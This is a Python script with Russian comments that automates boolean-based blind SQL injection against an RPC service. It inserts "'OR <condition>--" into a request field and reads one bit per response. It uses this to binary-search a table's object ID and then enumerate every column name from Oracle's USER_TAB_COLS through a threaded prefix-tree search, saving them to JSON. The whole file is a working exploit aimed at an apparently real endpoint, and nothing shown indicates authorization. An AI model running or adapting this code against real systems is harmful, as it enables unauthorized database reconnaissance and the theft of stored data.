"""Имена колонок таблицы обходом дерева префиксов (F-14).

Имена колонок в USER_TAB_COLS не читаются напрямую: условие с COLUMN_ID
не помещается в лимит поля (100 Б). Но помещается счётчик по префиксу:

    (SELECT COUNT(*) FROM USER_TAB_COLS WHERE TABLE_ID=<oid>
     AND SUBSTR(COLUMN_NAME,1,<n>)='<префикс>')

Счётчик отвечает, есть ли колонка с таким началом. Обходом дерева префиксов
восстанавливаются все имена: на каждом шаге проверяем, есть ли продолжение,
и перебираем алфавит.

TABLE_ID таблицы берём из USER_OBJECTS.OBJECT_ID: в USER_TABLES.TABLE_ID
доступ закрыт, OBJECT_ID — тот же идентификатор объекта.

    python3 column_trie.py [имя таблицы]
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame_v, decode, request  # noqa: E402

MAX_COND = 94
ALPHABET = ([chr(c) for c in range(48, 58)] + [chr(c) for c in range(65, 91)]
            + ['_'] + [chr(c) for c in range(97, 123)])
OUT = '/vercel/share/v0-project/data/grp/column_names.json'


def probe(cond):
    """Один бит: истинно ли условие."""
    if len(cond) > MAX_COND:
        raise ValueError('условие длиннее %d: %d' % (MAX_COND, len(cond)))
    frame = build_frame_v(ident='', fio='Тест', unp="'OR " + cond + "--", mode=10, doctype=12)
    st, data, el = request(frame)
    return '//OK[' in decode(data)


def object_id(name):
    """TABLE_ID таблицы: он лежит в USER_TAB_COLS, а в USER_TABLES закрыт."""
    inner = "(SELECT TABLE_ID FROM USER_TAB_COLS WHERE TABLE_NAME='%s')" % name
    lo, hi = 0, 10 ** 9
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if probe('%s BETWEEN %d AND 9E9' % (inner, mid)):
            lo = mid
        else:
            hi = mid - 1
    return lo


def prefix_hit(oid, prefix):
    """Есть ли колонка, имя которой начинается с prefix."""
    cond = ("(SELECT COUNT(*) FROM USER_TAB_COLS WHERE TABLE_ID=%d "
            "AND SUBSTR(COLUMN_NAME,1,%d)='%s')" % (oid, len(prefix), prefix))
    return probe(cond)


def children(oid, prefix, pool):
    """Все продолжения имени: символы, с которыми префикс продолжается."""
    probes = [(prefix + ch, len(prefix) + 1) for ch in ALPHABET]
    hits = list(pool.map(lambda item: prefix_hit(oid, item[0]), probes))
    return [probes[i][0] for i, hit in enumerate(hits) if hit]


def walk(oid, prefix, pool, out):
    """Рекурсивный обход дерева имён."""
    kids = children(oid, prefix, pool)
    if not kids:
        if prefix:
            out.append(prefix)
        return
    for kid in kids:
        walk(oid, kid, pool, out)


def main():
    table = sys.argv[1] if len(sys.argv) > 1 else 'REESTRFL_RN'
    oid = object_id(table)
    print('OBJECT_ID %s = %s' % (table, oid), flush=True)
    out = []
    with ThreadPoolExecutor(max_workers=12) as pool:
        walk(oid, '', pool, out)
    names = sorted(set(out))
    print('имена колонок (%d):' % len(names), names)
    result = {'table': table, 'object_id': oid, 'columns': names}
    with open(OUT, 'w') as fh:
        json.dump(result, fh, ensure_ascii=False, indent=1)
    print('сохранено: %s' % OUT)


if __name__ == '__main__':
    main()
